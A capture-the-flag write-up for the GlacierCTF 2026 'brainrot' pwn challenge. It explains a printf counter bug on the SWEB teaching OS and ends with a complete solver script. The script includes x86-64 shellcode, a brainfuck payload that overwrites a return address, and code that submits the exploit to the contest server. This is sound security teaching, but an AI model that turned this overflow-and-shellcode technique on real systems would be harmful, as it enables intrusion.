# brainrot

**Event:** GlacierCTF 2026
**Category:** pwn
**Flag:** `gctf{f4k3_f0rm4t_5tr1ng_1nj3ct10n_ee15c62b5}`

---

> I wrote a brainfuck interpreter!
> I don't know how to sandbox it properly, so i just put it into our educational OS.
>
> nc challs.glacierctf.com 13370

## Summary

A brainfuck interpreter running on SWEB, a teaching OS from TU Graz. The interpreter prints its output through a hand written printf, and that printf loses track of its buffer whenever it meets a specifier it does not know. Enough unknown specifiers let me walk off the end of a 256 byte stack buffer, repoint printf's saved return address, and jump into the brainfuck `input` buffer, which I had filled with SWEB shellcode that opens `/usr/flag`.

## What ships

The tarball has `bf.c`, the compiled `bf.sweb`, a 128 MB raw disk, and a small injector called `exe2minixfs`. The service takes one base64 line, decodes it to a file, injects that file into the minixfs on the disk as `/usr/prog`, then boots qemu with `-debugcon stdio`. The debug console is the only output channel I get.

`bf.c` reads from `/usr/prog`. The first line is the brainfuck source, the second line is the fake stdin that `,` consumes. It never touches real stdin, so the entire attack has to fit in that one file.

The disk carries three partitions. GRUB and the kernel live in a minix v1 `/boot`, a minix3 filesystem is mounted at `/usr`, and there is a third one I never needed. The interpreter itself is installed as `/usr/shell.sweb`, byte for byte the handed out `bf.sweb` (84128 bytes, matching sha256), and the fault RIPs in the console log land on `bf.sweb` addresses. Walking the minix3 root gave me `memtest.sweb`, `mult.sweb`, `shell.sweb`, `README.txt` and `flag`. There is exactly one `gctf` string in the whole 128 MB image, and it is that file, holding `gctf{fake_flag_solve_on_the_remote}` in the handout copy.

## Fixed addresses, and a format string that mostly is not one

`bf.sweb` is a static non-PIE ELF loaded at `0x8000000`, and it is not stripped. The globals I care about sit at constants:

```
input    0x8025a80    second line of my file
code     0x8029aa0    first line of my file
outbuf   0x801e120    output buffer
```

`emit()` copies tape bytes into `outbuf`, and the flush path ends in `printf(outbuf)`. `outbuf` is fully mine, so the first idea writes itself: format string, `%n`, overwrite something. I spent a while on that before checking the specifier table. The shipped printf has a jump table on the byte after `%`. It understands `%%`, `%c`, `%d`, `%f`, `%F`, `%o`, `%p`, `%s`, `%u`, `%x` and `%X`. There is no `%n`. Anything else drops into a default branch that just prints a literal `%`.

## The bug is in the default branch

I pulled the SWEB source (`isec-tugraz/sweb`, `userspace/libc/src/printf.c`) and then read the disassembly of the binary to make sure the two agreed. The default branch is:

```c
*output_string.ptr++ = '%';
++output_string.length;
```

and it never runs `--character_count`. The real `%%` case does decrement it. So an unknown specifier writes one byte and spends none of the 256 byte budget. `character_count` is only tested at the top of the loop, which means the buffer can be walked straight off its end.

What lands past the buffer is only the characters of my own format string, so the format string has to carry the payload itself.

## Landing on printf's return address

The frame layout in the shipped printf is fixed:

```
buffer                       rsp+0x70, 256 bytes
vararg register save area    rsp+0x170
saved rbx/rbp/r12..r15       rsp+0x228 .. rsp+0x250
return address               rsp+0x258
```

so the return slot is `0x1E8` bytes past the start of the buffer. Literal characters spend budget, specifiers do not: with N unknown specifiers and L literal bytes, the last byte written lands at `buffer+N+L`. The loop bails to its final `write()` once the budget hits zero, so at most 256 literal bytes are usable, which forces N of at least 232. I took N=236 and 252 literal bytes, and `236+252 = 488 = 0x1E8` exactly.

The value sitting there is `0x8000216`, the return into `main`'s flush path. The last three bytes of my format string rewrite its low three bytes:

```
0x08000216   ->   0x08025a80     (the input buffer)
```

The top bytes already read `0x0800`, so only three of them need to change. The payload is `"%n"` 236 times, `"A"` 252 times, then the bytes `80 5a 02`. That is 727 bytes: under the 1023 byte `outbuf` flush limit, and deliberately free of `0x0a`, since both the flush logic and the file parser split the file on newlines.

For what it is worth, the overflow is visible before the win. printf finishes by writing its whole (now overlong) buffer, so the console shows 236 `%`, then 252 `A`, then the three bytes, and the very next syscall is my `open`.

## Getting brainfuck to emit that

Writing the string with runs of `+` and `-` blows past the 4096 character source limit, so most of it has to come out of loops. Two counter cells and two character cells:

```
cell1 = '%' (37), cell2 = 'n' (110), cell0 = 236
[>.>.<<-]        print "%n" 236 times, decrementing cell0
cell3 = 252, cell4 = 'A'
<[>.<-]          print 252 'A's
then cells of 128, 90 and 2, with a '.' after each
```

Roughly 950 characters of brainfuck, comfortably inside 4096.

My first version of that loop was `[>.><-]`. It printed a `%`, stepped back one cell instead of two, and decremented the `%` cell itself, so the output was garbage and every cell value drifted from there. I found it by running the source through a twenty line brainfuck interpreter in Python before touching qemu. A boot costs twenty seconds and hands back a page fault to read; the simulator costs nothing and hands back a wrong byte, which is the cheaper first signal.

## The shellcode

SWEB syscalls go through `int 0x80`, number in `rax`, arguments in `rbx`, `rcx`, `rdx`, `rsi`, `rdi`. The numbers come out of the libc stubs: 1 exit, 2 fork, 3 read, 4 write, 5 open, 6 close.

NX is not a thing here. There is no NX bit anywhere under `arch/x86/64`, and the loader maps every user page with the same flags, so `input` is executable. The shellcode is 78 bytes: `open("/usr/flag", O_RDONLY)`, `read` into a scratch buffer, `write` to stdout, `exit`, with no `0x0a` anywhere.

One detail cost me a round trip. I passed 0 for the open flags, which is what `O_RDONLY` is on Linux. SWEB's `open` accepts it and returns a file descriptor, so the syscall log looked healthy, and then `read` came back -1. `MinixFSFile::read` starts with

```c
if (((flag_ & O_RDONLY) || (flag_ & O_RDWR)) && (f_inode_->getMode() & A_READABLE))
```

and in SWEB `O_RDONLY` is 1, not 0. Changing that one byte fixed the read. The log made it easy in hindsight: open returned fd 5, read returned -1, nothing else complained.

## Remote

The instance puts a 29 bit hashcash stamp in front of the program prompt. `hashcash -mb29 -r <resource>` takes a few seconds, send the token, then send the base64. The flag comes back on the write syscall debug line, because SWEB's console is the only place anything gets printed.

## Flag

```
gctf{f4k3_f0rm4t_5tr1ng_1nj3ct10n_ee15c62b5}
```

## About the f4k3 in the name

It deserves a paragraph because it looks like a decoy. The handout image ships `gctf{fake_flag_solve_on_the_remote}` at the same path, so a flag starting with `f4k3` is not obviously real. What settled it: the image contains exactly one `gctf` string in 128 MB, the minix3 root contains exactly one file that could hold a flag, and the live instance handed back this string out of that file. The name is also accurate about the bug. There is no real `%n` write here. The format string is fake; the counter desync is what does the work.

## Solver

Full script, challenge data to flag. Needs `python3` and `hashcash`; add `qemu-system-x86_64` and the handout if you want to run the payload locally with `handout/run.sh`.

```python
#!/usr/bin/env python3
"""GlacierCTF 2026 - brainrot. One-shot solver, challenge data -> flag."""
import base64
import re
import socket
import struct
import subprocess
import sys
import time

HOST, PORT = "challs.glacierctf.com", 13370

# absolute addresses in bf.sweb (static non-PIE ELF, p_vaddr 0x8000000)
INPUT = 0x8025A80        # the BF `input` buffer (line 2 of the program file)
PATH_OFF, BUF_OFF = 0x80, 0x100
RET_SLOT = 0x1E8         # printf buffer -> saved return address

N = 236                  # unknown specifiers ("%n"), one byte of slack each
FILL = RET_SLOT - N      # 252 literal bytes to walk up to the return slot

def shellcode(path_addr, buf_addr):
    b = b""
    b += b"\x48\xbb" + struct.pack("<Q", path_addr)   # mov rbx, path
    b += b"\xb9\x01\x00\x00\x00"                      # mov ecx, 1  (O_RDONLY)
    b += b"\x31\xd2"                                  # xor edx, edx
    b += b"\xb8\x05\x00\x00\x00"                      # mov eax, 5  (open)
    b += b"\xcd\x80"                                  # int 0x80
    b += b"\x48\x89\xc3"                              # mov rbx, rax (fd)
    b += b"\x48\xb9" + struct.pack("<Q", buf_addr)    # mov rcx, buf
    b += b"\xba\x00\x02\x00\x00"                      # mov edx, 512
    b += b"\xb8\x03\x00\x00\x00"                      # mov eax, 3  (read)
    b += b"\xcd\x80"
    b += b"\x48\x89\xc2"                              # mov rdx, rax (n)
    b += b"\xbb\x01\x00\x00\x00"                      # mov ebx, 1  (stdout)
    b += b"\xb9" + struct.pack("<I", buf_addr % 2**32)  # mov ecx, buf
    b += b"\xb8\x04\x00\x00\x00"                      # mov eax, 4  (write)
    b += b"\xcd\x80"
    b += b"\x31\xdb\xb8\x01\x00\x00\x00\xcd\x80"      # exit(0)
    return b

def input_blob(path=b"/usr/flag\x00"):
    sc = shellcode(INPUT + PATH_OFF, INPUT + BUF_OFF)
    if b"\n" in sc or b"\n" in path:                  # bf.c splits the file on 0x0a
        raise ValueError("newline in payload")
    buf = bytearray(sc)
    buf += b"\x00" * (PATH_OFF - len(buf))
    buf += path
    buf += b"\x00" * (BUF_OFF - len(buf))
    return bytes(buf)

def bf_program():
    """Emit "%n"*N + "A"*FILL + 80 5a 02 into outbuf, using loops so the
    brainfuck source stays under CODE_CAP (4096 characters)."""
    c = []
    c.append(">" + "+" * 0x25)          # cell1 = '%'
    c.append(">" + "+" * 0x6E)          # cell2 = 'n'
    c.append("<<" + "+" * N)            # cell0 = repeat counter
    c.append("[>.>.<<-]")               # print "%n", decrement cell0
    c.append(">>>" + "+" * FILL)        # cell3 = filler counter
    c.append(">" + "+" * 0x41)          # cell4 = 'A'
    c.append("<[>.<-]")                 # print FILL x 'A'
    c.append(">>" + "+" * 0x80 + ".")   # low byte of 0x08025a80
    c.append(">" + "+" * 0x5A + ".")
    c.append(">" + "+" * 0x02 + ".")
    return "".join(c).encode()

def program(path=b"/usr/flag\x00"):
    return bf_program() + b"\n" + input_blob(path)

def solve_remote(prog, timeout=240):
    s = socket.create_connection((HOST, PORT), timeout=30)
    s.settimeout(20)
    banner = b""
    while b"Hashcash token:" not in banner:
        d = s.recv(4096)
        if not d:
            raise RuntimeError("closed before PoW prompt: %r" % banner)
        banner += d
    res = re.search(rb"-r (\S+)", banner).group(1).decode()
    token = subprocess.run(["hashcash", "-mb29", "-r", res],
                           capture_output=True, text=True, timeout=timeout).stdout.strip()
    s.sendall(token.encode() + b"\n")
    buf = b""
    while b"program>" not in buf:
        d = s.recv(4096)
        if not d:
            raise RuntimeError("PoW rejected: %r" % buf)
        buf += d
    s.sendall(base64.b64encode(prog) + b"\n")
    out = b""
    deadline = time.time() + 120
    while time.time() < deadline:
        try:
            d = s.recv(65536)
        except socket.timeout:
            if b"gctf{" in out:
                break
            continue
        if not d:
            break
        out += d
        m = re.search(rb"gctf\{[^}]*\}", out)
        if m:
            return m.group(0).decode()
    return None

if __name__ == "__main__":
    prog = program()
    sys.stderr.write("[*] program %d bytes, format string %d bytes\n"
                     % (len(prog), N * 2 + FILL + 3))
    flag = solve_remote(prog)
    print(flag if flag else "no flag in output")
    sys.exit(0 if flag else 1)
```

The same payload run under `handout/run.sh` prints the handout's own flag file, which is how I checked the chain before pointing it at the live instance.
